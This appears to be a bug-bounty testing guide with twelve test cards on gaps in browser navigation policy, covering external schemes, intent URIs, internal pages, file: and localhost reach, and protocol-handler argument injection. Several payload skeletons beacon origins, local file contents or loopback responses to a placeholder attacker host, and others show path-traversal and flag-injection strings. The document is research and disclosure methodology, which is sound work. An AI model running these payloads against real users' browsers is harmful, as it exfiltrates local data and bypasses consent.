---
description: >-
  12 test cards for what web content may navigate to: external apps, internal
  pages, local files, trust laundering, protocol-handler argument injection.
---

# NAV · Outbound Navigation Policy (External Apps, Internal Pages, Local Files)

Web content constantly asks the browser to navigate _somewhere_: to another app (`tel:`, `intent:`), to an internal page (`browser://…`), to a local file (`file:`), or to the app's own schemes. Browsers enforce a policy on those targets. This module tests where the policy has gaps.

**Root cause pattern:** the policy is enforced for one navigation type (a link click) but not for redirects, sub-frames, popups, opener navigations or **feature-initiated loads**; prompts cover only the _first_ hop; features that read a URL out of content and load it themselves convert attacker input into a _browser-initiated, trusted_ navigation ("trust laundering").

**Attacker models:** `W` · `F` · `L` · `A`. **Typical programs that pay:** browser programs (policy bypass with impact), app programs (own-scheme invocation, local file reach).

{% hint style="info" %}
**Start here.** NAV-05/06 (internal-page navigation and trust laundering — the richest recent bug stream), NAV-01/02 (external-app prompts), NAV-04 (web content invoking the app's own schemes → EXT handlers with web-controlled input).
{% endhint %}

| ID     | Case                                                                          | Attacker | Gesture | Oracle                 | Typical program fit |
| ------ | ----------------------------------------------------------------------------- | -------- | ------- | ---------------------- | ------------------- |
| NAV-01 | External-scheme launch without prompt or gesture                              | W        | G0–G1   | external effect        | browser             |
| NAV-02 | Callback chains through intermediary apps                                     | W        | G1      | external effect        | browser             |
| NAV-03 | Android `intent:` from web                                                    | W        | G0–G1   | native result          | browser / app       |
| NAV-04 | Web content invoking the app's own schemes                                    | W, F     | G0      | beacon / native result | app                 |
| NAV-05 | Top-level navigation to internal pages from frame / popup / opener / redirect | W, F     | G0      | native result          | browser             |
| NAV-06 | Trust laundering through features that re-submit page-supplied URLs           | W, C     | G1–G2   | native result          | browser             |
| NAV-07 | `javascript:` / `data:` via secondary gestures                                | W        | G2      | beacon                 | browser             |
| NAV-08 | `file:` / `content:` reach from web content                                   | W        | G0      | cross-origin read      | browser / app       |
| NAV-09 | Custom scheme handlers and local asset loaders                                | W        | G0      | cross-origin read      | app                 |
| NAV-10 | Policy parity: private mode, popups, background tabs, in-app browser          | W        | G0      | external effect        | browser             |
| NAV-11 | Localhost / private-network reach                                             | W        | G0      | header log             | browser / app       |
| NAV-12 | Desktop protocol-handler registration: argument injection                     | W, L     | G0–G1   | native result          | browser (desktop)   |

<details>

<summary><strong>NAV-01 — External-scheme launch without prompt or gesture (telephony, messaging, install, settings, store)</strong></summary>

**Why it works:** the policy that asks "open this app?" is tied to a user-gesture flag and a scheme allowlist; redirects, timers, frames and popups often lose or fake the gesture.

**Attacker / gesture:** `W` · `G0–G1` · **Class:** CWE-939 / CWE-1021

**Steps**

1. Host pages that try each trigger **without** a tap and **with** one tap: `location=`, `<a>.click()`, `window.open`, `<iframe src>`, `meta refresh`, server `302`, `<form>` submit, `setTimeout`.
2. Targets: `tel:`, `sms:`, `facetime:`, `facetime-audio:`, `mailto:`, `itms-apps:`, `prefs:`/`app-settings:`, other apps' schemes, `intent:` (Android, NAV-03). **Use your own device/number; do not place calls to third parties** — a prompt-less _dial screen_ is the observation.
3. Record whether a confirmation appears and what origin it names (SPF-11).

**Payload skeleton**

```html
<script>setTimeout(() => { location.href = 'tel:<your-own-test-number>'; }, 300);</script>
<iframe src="facetime:<your-own-test-id>" hidden></iframe>
```

**Oracle:** external effect — the other app opens (or a call UI appears) without the prompt; before/after screenshots.

**Controls:** the same trigger _with_ a tap shows the documented prompt.

**Differential baseline:** upstream browser (the policy often exists there already; a _vendor_ regression/omission is the target).

**Sweep:** incognito (NAV-10), sub-frames, popups, redirect chains of 2+ hops.

**Kill rules:** the OS (not the browser) shows its own confirmation (`tel:` dial confirm) — this is the OS control, not a bypass; needs a tap.

**Impact:** call/message initiation without consent (phone and facetime schemes have historically been the clearest).

**Chains to:** NAV-02 · **Prior art:** CVE-2016-8507 (facetime:// without approval).

</details>

<details>

<summary><strong>NAV-02 — Callback chains through intermediary apps that launder a second scheme</strong></summary>

**Why it works:** the browser's prompt policy covers the _first_ app it opens; that app (Shortcuts, authenticators, wallet, x-callback-url apps) later opens a URL it was given — and the browser never sees the final destination.

**Attacker / gesture:** `W` · `G1` · **Class:** CWE-939

**Steps**

1. List installed apps that accept `x-success`/`x-error`/`x-cancel`-style callback URLs or `redirect=` parameters (system Shortcuts app is the classic).
2. Craft a page whose single link opens the intermediary with a callback pointing at a guarded scheme (confirm exact parameter names against the intermediary's documentation).
3. Tap the link; observe whether the guarded scheme opens without the browser's prompt.

**Payload skeleton**

```html
<a href="<intermediary-scheme>://<action>?<name>=<x>&<error-callback-param>=tel%3A%2F%2F<your-own-test-number>">Continue</a>
```

**Oracle:** external effect (guarded scheme opened; the browser never prompted).

**Controls:** a direct link to the guarded scheme shows the browser's prompt.

**Differential baseline:** upstream browser (policy fixed there? then the vendor fork is behind).

**Kill rules:** the intermediary shows its own confirmation before the callback; callbacks restricted to https.

**Impact:** consent bypass for a dangerous scheme from one tap.

**Chains to:** NAV-01 · **Prior art:** CVE-2026-13795 (Chrome for iOS: navigation restrictions bypassed via a crafted page).

</details>

<details>

<summary><strong>NAV-03 — Android intent: from web: component targeting, extras injection, fallback URL, non-exported reach</strong></summary>

**Why it works:** `intent://…#Intent;…;end` URLs let a web page choose a package, component and extras. Browsers must strip or neutralise dangerous parts (component, selector, `FLAG_GRANT_*`) and gate by gesture; omissions allow reaching non-exported components, other apps' content providers, or the browser's own internal activities.

**Attacker / gesture:** `W` · `G0–G1` · **Class:** CWE-926 / CWE-927

**Steps**

1. Build intent URIs targeting (a) your own test app, (b) a _non-exported_ component of the browser itself, (c) a content/file provider, with `component=`, `S.<key>=<string>`, `launchFlags=`, `SEL;` selector sections.
2. Trigger via link click, redirect, iframe and `window.open`; check the gesture requirement and the confirmation UI.
3. Test the fallback: `S.browser_fallback_url=<url>` with `javascript:`/`file:`/`intent:` values.

**Payload skeleton**

```
intent://<host>/<path>#Intent;scheme=<scheme>;package=<test-app-package>;component=<package>/<activity>;S.extra=<value>;S.browser_fallback_url=<url>;end
```

**Oracle:** native result — component launched / extra received (log in your test app); `adb logcat | grep ActivityTaskManager` as supporting evidence.

**Controls:** an intent without `component`/`selector` behaves as the documented implicit intent.

**Differential baseline:** upstream Chromium on Android strips components and selectors — a fork that does not is the finding.

**Kill rules:** needs the target component to be exported anyway (then no escalation); gesture required and prompt shown.

**Chains to:** EXT-11, DLF-07 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>NAV-04 — Web content invoking the app's own schemes (reaches EXT handlers with web-controlled input)</strong></summary>

**Why it works:** the vendor's own custom schemes are meant for _external_ callers; a **web page** can open them too, so every EXT weakness becomes remotely reachable by any page the user visits — often _without_ the "open in app?" prompt (because the app is already the foreground).

**Attacker / gesture:** `W`, `F` · `G0` · **Class:** CWE-939

**Steps**

1. Take the best EXT-02/03/12 payloads and trigger them **from a page**: `location=`, `<a>`, `<iframe>`, `window.open`, `302`.
2. Compare with delivering them from outside (EXT): is there a prompt, a gesture requirement, a "came from web" check?
3. Test from sub-frames and popups; test redirects from your page to the scheme.

**Payload skeleton**

```html
<script>location.href = '<scheme>://<action>?<param>=javascript:navigator.sendBeacon(\'https://<attacker-host>/log?case=NAV-04\',location.origin)';</script>
```

**Oracle:** execution-context beacon / header log, **with the page as the only trigger**.

**Controls:** from the same page, a _third-party_ app's scheme shows the browser's prompt.

**Kill rules:** web-originated navigations to the app's own schemes are blocked or prompted.

**Impact:** upgrades `L`-model deeplink bugs to **remote, no-install** exploitation (state this precisely in reports).

**Chains to:** EXT-02, EXT-12 · **Prior art:** CVE-2024-10474 (internal links could use the app's deeplink scheme, circumventing URL safety checks).

</details>

<details>

<summary><strong>NAV-05 — Top-level navigation to internal or privileged pages from sub-frame, popup, opener, redirect, meta refresh</strong></summary>

**Why it works:** the guard "web content cannot load `<internal>://`" checks the _initiator_ inconsistently — a sub-frame's top navigation, a window's `opener.location`, or a redirect may be judged by the wrong frame or the wrong URL.

**Attacker / gesture:** `W`, `F` · `G0` · **Class:** CWE-693 / CWE-863

**Steps**

1. List internal schemes/pages (settings, version, flags, downloads, vendor store pages).
2. Attempt each from: `top.location = …` inside an iframe; `window.opener.location = …` from a popup (with and without `noopener`); a `302`; `<meta refresh>`; `<a target=_blank rel=opener>`.
3. Observe whether the internal page loads, and whether it then has WebUI/message privileges (BRG-14).

**Payload skeleton**

```html
<iframe srcdoc="<script>top.location='<internal-scheme>://<page>'<\/script>"></iframe>
<a href="https://<attacker-host>/opener.html" target="_blank" rel="opener">open</a>
<!-- opener.html: window.opener.location = '<internal-scheme>://<page>' -->
```

**Oracle:** native result — internal page rendered (screenshot) and, if it has handlers, a message round-trip.

**Controls:** direct top-level navigation from the page is blocked.

**Differential baseline:** upstream browser.

**Kill rules:** the page loads but is inert (no handlers, no secrets); internal pages not reachable at all.

**Impact:** privileged-page access → combine with BRG-14 / settings changes.

**Chains to:** BRG-14, NAV-06 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>NAV-06 — Trust laundering: features that re-submit page-supplied URLs as browser-initiated</strong></summary>

**Why it works:** reading list/offline pages, suggestions, context menus, QR/lens, link previews, translate and reader all _extract a URL from content and load it themselves_. If the load goes through the "browser-initiated" path, scheme restrictions that apply to web-initiated loads are skipped.

**Attacker / gesture:** `W`, `C` · `G1–G2` · **Class:** CWE-441 (confused deputy)

**Steps**

1. For each feature, find where a URL comes from content (link target, `rel=canonical/alternate`, `og:url`, AMP link, QR text, image text).
2. Put a restricted URL there (`<internal-scheme>://…`, `javascript:`, `file:`, own-app scheme) and invoke the feature as a user would.
3. Check whether the load happens, in which context (new tab, background WebView), and with what privileges.

**Payload skeleton**

```html
<link rel="canonical" href="<internal-scheme>://<page>">
<link rel="amphtml" href="javascript:navigator.sendBeacon('https://<attacker-host>/log?case=NAV-06',location.href)">
```

**Oracle:** native result (internal page / script executed) after one feature invocation.

**Controls:** the same URL typed by the user is _expected_ to work; the finding is that **web content** can cause it.

**Kill rules:** the feature validates `http(s)` before loading; the load is rendered inert.

**Impact:** privileged-page access or script execution in a background trusted context.

**Chains to:** NAV-05, FTR-01, FTR-12 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>NAV-07 — javascript: and data: through secondary gestures: open-in-new-tab, drag to omnibox, bookmarklet, paste-and-go, download</strong></summary>

**Why it works:** top-level `javascript:` is blocked on the main navigation path but not on _other_ paths that share the loader: context-menu actions, drag-and-drop, "open link in new tab", downloads, reading list.

**Attacker / gesture:** `W` · `G2` · **Class:** CWE-79 (UXSS if it runs in a victim origin)

**Steps**

1. Page with links whose `href` is `javascript:…`, offered via: long-press → open in new tab/private tab; drag onto the address bar (iPad/desktop); "download link"; "add to reading list"; "copy link → paste & go".
2. The script should run on the _current top origin_ (that is what UXSS means) — set up a victim-origin marker page and trigger from there if the feature acts on a link in that page.

**Payload skeleton**

```html
<a href="javascript:navigator.sendBeacon('https://<attacker-host>/log?case=NAV-07',location.origin)">Open in new tab</a>
```

**Oracle:** execution-context beacon (origin = victim or `about:blank`?).

**Controls:** plain tap on the link is blocked.

**Kill rules:** gesture count > the program's limit (programs excluding user interaction will exclude this; report to app programs only if it ends in data access). A URL the user _dragged or pasted into the omnibox themselves_ is treated upstream as user-entered (Chromium tracker 444986220, closed as intended behaviour) — the finding must be a _secondary_ gesture that is not the omnibox.

**Chains to:** ISO-01, SPF-03 · **Prior art:** CVE-2025-23108, CVE-2024-31393, CVE-2024-43111.

</details>

<details>

<summary><strong>NAV-08 — file: and content: reach from web content; privileges of the local-file origin</strong></summary>

**Why it works:** opening `file:` from a web page, or loading downloaded/saved HTML as `file:`, gives the document a local origin that may read other local files or call local-only features.

**Attacker / gesture:** `W` · `G0–G2` · **Class:** CWE-73 / CWE-200

**Steps**

1. `window.open('file:///<test-file>')`, `<a href=file://…>`, `<iframe src=file://…>`, server redirect to `file:`; Android `content://` equivalents.
2. If a local HTML opens (a downloaded or saved page you control), test what it can read: `fetch('file:///…')`, `XMLHttpRequest`, `<iframe>` of other local files, access to the app's data folder.
3. Check `allowFileAccessFromFileURLs` / `allowUniversalAccessFromFileURLs` equivalents in WebView-based apps (ISO-07).

**Payload skeleton**

```js
fetch('file:///<test-file>').then(r => r.text()).then(t => navigator.sendBeacon('https://<attacker-host>/log?case=NAV-08', t.slice(0,100)));
```

**Oracle:** cross-origin read — a marker file's content reaches the listener.

**Controls:** the same fetch from an https page fails.

**Kill rules:** web content cannot reach `file:`; local files open in a sandbox with an opaque origin.

**Chains to:** DLF-04, ISO-06, ISO-07 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>NAV-09 — Custom scheme handlers and local asset loaders: path traversal, origin assigned to local content</strong></summary>

**Why it works:** apps serve local resources through custom schemes (`app-asset://`, `<scheme>-resource://`, `WKURLSchemeHandler`, WebViewAssetLoader). The handler maps URL path → file path; missing normalisation allows traversal, and the origin given to the served content may be shared with sensitive pages.

**Attacker / gesture:** `W` · `G0` · **Class:** CWE-22

**Steps**

1. Find registered custom schemes for web content (strings, `setURLSchemeHandler`, intent/asset loader hosts).
2. From a page (if reachable) or a deeplink, request `<custom>://<host>/../../Library/Preferences/…`, encoded variants (`%2e%2e`, `..%2f`, double encoding, backslashes).
3. Check whether content is served and what origin the resulting document has.

**Payload skeleton**

```
<custom-scheme>://<host>/..%2f..%2f<sensitive-relative-path>
```

**Oracle:** cross-origin read — contents of an app file reach the listener via script in a page that can load the handler.

**Controls:** an intended asset path loads.

**Kill rules:** the scheme is reachable only from app-owned pages; traversal normalised.

**Chains to:** ISO-07, LOC-02 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>NAV-10 — Policy parity across private mode, popups, background tabs and in-app browser</strong></summary>

**Why it works:** checks are added to the main tab controller and forgotten in the other code paths; each surface has its own navigation delegate.

**Attacker / gesture:** `W` · `G0` · **Class:** CWE-693

**Steps**

1. Take every blocked/prompted case from NAV-01…NAV-08 and replay in: private/incognito tab, `window.open` popup, background tab (`target=_blank` + `rel=noopener`), the in-app browser used by other vendor apps, the "open link in" preview.
2. Table: case × surface → blocked / prompted / allowed.

**Oracle:** external effect or beacon per surface.

**Controls:** main-tab result.

**Kill rules:** none; any divergent cell is the lead.

**Prior art:** no public reference collected.

</details>

<details>

<summary><strong>NAV-11 — Localhost and private-network reach to companion or debug listeners</strong></summary>

**Why it works:** apps and companion tools run local HTTP/WebSocket listeners (reader helpers, sync agents, debug servers). A web page — or a link opened in the browser — can reach `127.0.0.1` and RFC1918 hosts unless the browser blocks it, and the listener often trusts any local caller.

**Attacker / gesture:** `W`, `L` · `G0` · **Class:** CWE-306 / CWE-918 (client-side)

**Steps**

1. Identify local ports the app/companions open (`lsof -iTCP -sTCP:LISTEN` on desktop; `netstat`/Frida on mobile jailbroken lab).
2. From a hosted page, `fetch('http://127.0.0.1:<port>/…')` and WebSocket probes; test `localhost`, `[::1]`, DNS names that resolve to loopback.
3. Open the URL as a **deeplink** target (EXT-02): does the app load loopback/private addresses?

**Payload skeleton**

```js
fetch('http://127.0.0.1:<port>/<path>').then(r=>r.text()).then(t=>navigator.sendBeacon('https://<attacker-host>/log?case=NAV-11',t.slice(0,200)));
```

**Oracle:** header log / cross-origin read from the local service.

**Controls:** upstream browser private-network-access preflights.

**Kill rules:** requires the user to run a service you installed; listener binds only to a Unix socket or requires auth.

**Chains to:** NAV-06 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>NAV-12 — Desktop OS protocol-handler registration: argument injection into the browser command line</strong></summary>

**Why it works:** the browser registers `http(s)`/custom protocols with the OS; the URL is passed to the process as a command-line argument. If the URL is not quoted or terminated with `--`, extra browser flags can be injected (`--user-data-dir`, `--load-extension`, `--renderer-cmd-prefix`).

**Attacker / gesture:** `W`, `L` · `G0–G1` · **Class:** CWE-88

**Steps**

1. Identify registered handlers (Windows registry `HKCR\<protocol>\shell\open\command`, macOS `lsregister -dump`, Linux `.desktop` `Exec=`).
2. From a page or another app, open `<scheme>://x --user-data-dir=<tmp-dir>`-style URLs (encode spaces); observe the browser process command line.
3. Use a **benign** flag and read the command line as the oracle.

**Payload skeleton**

```
<scheme>://x%20--user-data-dir=<tmp-dir>
```

**Oracle:** native result — process command line contains the injected flag (`ps`/Process Explorer), or the profile directory is created at `<tmp-dir>`.

**Controls:** a normal URL launches normally.

**Kill rules:** the OS or browser quotes the argument; only reachable with local code execution.

**Chains to:** LOC-08 · **Prior art:** CVE-2018-1000006 (Electron: protocol-handler argument injection on Windows).

</details>

## Sweeps and chains

* **Sibling sweep:** every restricted target (NAV-01 list, internal schemes, `file:`, own schemes) × every trigger (link, redirect, popup, frame, feature) — one table.
* **Chains:** NAV-04 → EXT-12 (remote debug-URL abuse) · NAV-06 → NAV-05 → BRG-14 (laundered load → privileged page → message handlers) · NAV-02 → NAV-01 (consent bypass).
* **Regression lane:** keep the table; re-run after every engine rebase and after any fix of a single trigger (siblings regress).

## Kill rules for this module

* [ ] The OS itself shows a confirmation (system dial confirm, Open-in-App sheet) → not a browser bypass.
* [ ] Needs more than one gesture where the program forbids user interaction → downgrade.
* [ ] Internal page loads but has no handlers, data or settings → no impact.
* [ ] Reproduces on the upstream browser at the same milestone → upstream issue.
* [ ] Needs a custom build, jailbreak/root or a changed default setting → kill.

## References

CVE-2016-8507 · CVE-2026-13795 · CVE-2024-10474 · CVE-2025-23108 · CVE-2024-31393 · CVE-2024-43111 · CVE-2018-1000006.
